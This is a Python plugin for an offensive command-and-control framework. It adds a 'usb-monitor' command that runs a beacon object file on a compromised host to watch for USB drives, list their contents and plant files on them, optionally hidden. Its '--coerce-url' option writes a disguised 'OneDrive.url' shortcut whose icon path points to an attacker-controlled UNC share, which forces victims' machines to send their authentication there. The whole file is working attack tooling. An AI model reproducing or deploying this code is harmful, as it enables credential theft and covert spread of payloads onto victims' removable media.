import conquest
import os.path
import re

ASYNC_DLL = conquest.resources_root() + "/async-bof-loader/dist/async-bof.dll"
EXPORT_FUNC = "Run"
SCRIPT_DIR = os.path.dirname(__file__)

if not os.path.exists(ASYNC_DLL):
    raise FileNotFoundError(f"Async BOF DLL not found: {ASYNC_DLL}")

# Action type bitmask
ACTION_NONE = 0         # 0x00
ACTION_LIST = 1 << 0    # 0x01 
ACTION_PUT = 1 << 1     # 0x02

UNC_PATTERN = re.compile(r"^\\\\[^\\]+\\[^\\]+$")

def create_url(unc_target):
    return (
        "[InternetShortcut]\r\n"
        f"URL=https://google.com\r\n"
        f"IconFile={unc_target}\\icon.ico\r\n"
        "IconIndex=0\r\n"
    ).encode('utf-8')


def _usbMonitor(agentId, cmdline, args):
    list_files = conquest.get_bool(args, 0)
    put_file_path = conquest.get_string(args, 1)
    target = conquest.get_string(args, 2)
    name = conquest.get_string(args, 3)
    hidden = conquest.get_bool(args, 4)
    
    action = ACTION_NONE
    file_contents = b""
    file_name = ""

    if list_files:
        action |= ACTION_LIST

    if put_file_path:
        try:
            with open(put_file_path, 'rb') as f:
                file_contents = f.read()
        except Exception as e:
            conquest.error(agentId, f"Failed to read file: {e}", cmdline)
            return
        action    |= ACTION_PUT
        file_name  = name if name else os.path.basename(put_file_path)
    
    elif target:
        if not UNC_PATTERN.match(target):
            conquest.error(agentId, f"Invalid target format: expected \\\\<host>\\<share>, got: {target}", cmdline)
            return

        action |= ACTION_PUT
        file_contents = create_url(target)
        file_name = name if name else "OneDrive.url"
        hidden = True

    bof = os.path.join(SCRIPT_DIR, "usb-monitor.x64.o")
    params = conquest.bof_pack("izbi", [
        action,
        file_name,
        file_contents,
        int(hidden),
    ])

    if os.path.exists(bof):
        conquest.execute_alias(agentId, cmdline, f"dll {ASYNC_DLL} {EXPORT_FUNC} {conquest.async_bof_pack(bof, params)}")
    else:
        conquest.error(agentId, f"Failed to open object file: {bof}", cmdline)

cmd_usbMonitor = (
    conquest.createCommand(name="usb-monitor", description="Notify when a USB device is connected/disconnected (async).", example="usb-monitor",
                           message="Tasked agent to notify when a USB device is connected or disconnected.", mitre=["T1120"])
            .addFlagBool("--list", "list-files", "List files and directories on the connected USB drive.")
            .addFlagString("--put", "file", "Upload a file to the connected USB drive.")
            .addFlagString("--coerce-url", "target", "Upload a malicious .url file to the connected USB drive to force authentication to an attacker-controlled system.\nExpected format: \\\\<hostname>\\<share>.")
            .addFlagString("--name", "name", "Name of the uploaded file (default: source file name).") 
            .addFlagBool("--hidden", "hidden", "Hide the uploaded file on the USB drive.")
            .setHandler(_usbMonitor)
).registerToGroup("situational awareness")

